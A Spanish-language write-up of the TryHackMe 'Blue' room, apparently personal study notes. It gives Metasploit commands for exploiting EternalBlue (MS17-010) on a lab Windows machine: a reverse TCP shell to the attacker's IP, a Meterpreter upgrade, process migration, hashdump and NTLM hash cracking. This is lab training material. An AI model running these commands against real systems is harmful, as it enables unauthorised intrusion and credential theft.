---
title: Blue
parent: Rooms
nav_order: 1
---

# Blue (room) — EternalBlue de punta a punta

Room de TryHackMe: explotar una Windows vulnerable a MS17-010 (EternalBlue), ganar foothold, escalar y lootear. Víctima standalone (WORKGROUP), Windows Server 2012 R2.

## 1. Scanning (nmap)
- **La máquina no responde a ping (ICMP)** → hay que agregar `-Pn` o nmap la cree caída y no escanea.
```
nmap -sV -sC -Pn --script vuln -oN blue.nmap <IP>
```
- `-sV` versiones, `-sC` scripts default, `-Pn` saltear host discovery, `--script vuln` scripts de vulnerabilidades, `-oN` guardar salida.
- El `--script vuln` tarda varios minutos (corrió en ~5 min). Detectó: `smb-vuln-ms17-010: VULNERABLE`.
- Puertos abiertos < 1000: **3** (135, 139, 445). La vuln: **ms17-010**.

## 2. Elegir el exploit (eternalblue vs psexec)
- `search ms17-010` lista varios. Los dos exploits:
  - `exploit/windows/smb/ms17_010_eternalblue` → explota el bug de SMBv1 (kernel pool corruption). **NO necesita credenciales.** ← el de esta room.
  - `exploit/windows/smb/ms17_010_psexec` → variante que **necesita credenciales válidas** (técnica psexec).
- **Cómo decidir cuál (método reproducible):** `use <módulo>` + `show options`. Si aparecen `SMBUser`/`SMBPass` → usa credenciales. Si no → entra por el bug.
  - Sin credenciales → eternalblue. Con credenciales → psexec (más estable).

## 3. Explotación
```
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <IP>
set LHOST <IP_atacante>
set payload windows/x64/shell/reverse_tcp   # la room lo pide a fines didácticos (shell cmd, no meterpreter)
exploit
```
- Opción obligatoria a setear (estaba vacía): **RHOSTS**.
- Cae una shell `C:\Windows\system32>` = foothold. EternalBlue puede necesitar reintentos (`exploit` de nuevo) o reboot de la VM si falla.
- Mandar la shell al background: `CTRL+Z` → `y`.

## 4. Upgradear la shell a Meterpreter
```
use post/multi/manage/shell_to_meterpreter
set SESSION 1          # el Id de la shell (verificar con 'sessions')
set LHOST <IP_atacante>  # setear a mano (detrás de VPN la autodetección puede fallar)
run
```
- Opción obligatoria a cambiar: **SESSION** (viene en `-1`).
- Abre una **nueva** sesión Meterpreter (ej. session 2). Entrar con `sessions -i 2`.

## 5. Escalada y estabilización
```
getsystem    # -> "Already running as SYSTEM" (EternalBlue da SYSTEM directo, toca el kernel)
getuid       # -> NT AUTHORITY\SYSTEM
```
- **Migrar a un proceso estable de SYSTEM** (aunque sea SYSTEM, el proceso actual puede ser inestable):
  - `ps` → elegir un proceso `NT AUTHORITY\SYSTEM` + `x64` + de larga vida (ej. `spoolsv.exe`).
  - `migrate <PID>` → migrar es inestable; si falla, reintentar o elegir otro proceso.

## 6. Loot: hashdump + crackeo
```
hashdump    # funciona (máquina standalone, usuarios en SAM local; en un DC fallaría)
```
- Usuario interesante: `Jon` → hash NTLM. Crackeado con **https://crackstation.net/** (o `hashcat -m 1000`).

## 7. Las 3 flags (ubicaciones clave de Windows)
- **flag1** — *system root* → `C:\flag1.txt`
- **flag2** — *donde Windows guarda las passwords* → `C:\Windows\System32\config\` (la SAM). Windows a veces la borra; si no está, reiniciar y re-explotar.
- **flag3** — *excelente lugar para lootear, cosas de Administrators* → perfil del Administrator (`C:\Users\Administrator\...`).
- Truco: `search -f flag*.txt` lista las tres rutas de una; después `cat <ruta>`.

---
